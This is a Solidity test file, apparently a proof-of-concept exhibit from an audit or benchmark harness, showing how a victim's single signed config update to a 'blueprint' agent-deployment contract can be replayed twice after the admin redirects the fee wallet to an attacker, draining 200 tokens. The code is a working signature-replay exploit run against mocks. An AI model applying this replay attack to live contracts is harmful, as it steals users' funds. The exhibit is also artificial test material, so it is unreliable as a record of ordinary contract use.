// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_9004_L08b1b2_r3 is ExhibitHarness {
    uint256 private constant VICTIM_PK = 0xB0B;
    uint256 private constant ATTACKER_PK = 0xA11CE;

    address private victim;
    address private attacker;

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 1e18);
    }

    function _createAndPickup() private returns (bytes32 reqID) {
        mockToken.mint(victim, 1000e18);

        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        vm.prank(victim);
        reqID = blueprint.createAgentWithToken(
            projectId, "proposal", address(0), "server", address(mockToken)
        );

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projectId, reqID);
    }

    function _signUpdate(string memory cfg) private view returns (bytes memory) {
        bytes32 digest =
            blueprint.getRequestDeploymentDigest(projectId, cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_victim_signature", 1);

        victim = vm.addr(VICTIM_PK);
        attacker = vm.addr(ATTACKER_PK);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setupPayment();
        address legitFeeWallet = blueprint.feeCollectionWalletAddress();
        bytes32 reqID = _createAndPickup();

        string memory cfg = "updated-config";
        bytes memory sig = _signUpdate(cfg);

        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setFeeCollectionWalletAddress(attacker);

        uint256 beforeBal = mockToken.balanceOf(victim);

        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, reqID, cfg, sig
        );

        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, reqID, cfg, sig
        );

        uint256 victimLoss = beforeBal - mockToken.balanceOf(victim);
        uint256 attackerGain = mockToken.balanceOf(attacker);

        _impact("victim_loss", victimLoss);
        _impact("attacker_gain", attackerGain);
        _impact("fund_loss", victimLoss);

        assertEq(victimLoss, 200e18, "victim not drained");
        assertEq(attackerGain, 200e18, "attacker not paid");
        assertEq(mockToken.balanceOf(legitFeeWallet), 1e18, "legit fee wallet got update fees");
    }
}
